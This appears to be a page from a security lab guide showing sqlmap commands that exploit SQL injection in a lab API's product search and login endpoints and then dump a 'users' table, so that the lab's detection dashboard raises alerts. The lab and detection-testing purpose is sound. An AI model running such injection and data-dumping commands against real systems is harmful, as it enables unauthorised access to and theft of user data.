# sqlmap (optional, automated SQL injection)

sqlmap can confirm and exploit the injection points automatically, and ships with Kali.

```bash
# Product search (GET-based injection)
sqlmap -u "http://target-api:4000/v1/products?q=test" --batch --dbms=postgresql

# Login (POST-based injection)
sqlmap -u "http://target-api:4000/v1/login" --batch --dbms=postgresql \
  --data '{"email":"test","password":"test"}' --headers="Content-Type: application/json"

# Once sqlmap confirms the injection, dump the users table:
sqlmap -u "http://target-api:4000/v1/products?q=test" --batch -D shopdb -T users --dump
```
Run this from the Kali container on `lab-net` (see `hydra.md` for how to start it), so
`target-api` resolves by container name. Each request still passes through the normal
logging middleware, so the dashboard's `SQL_INJECTION` alerts should fire while sqlmap runs.
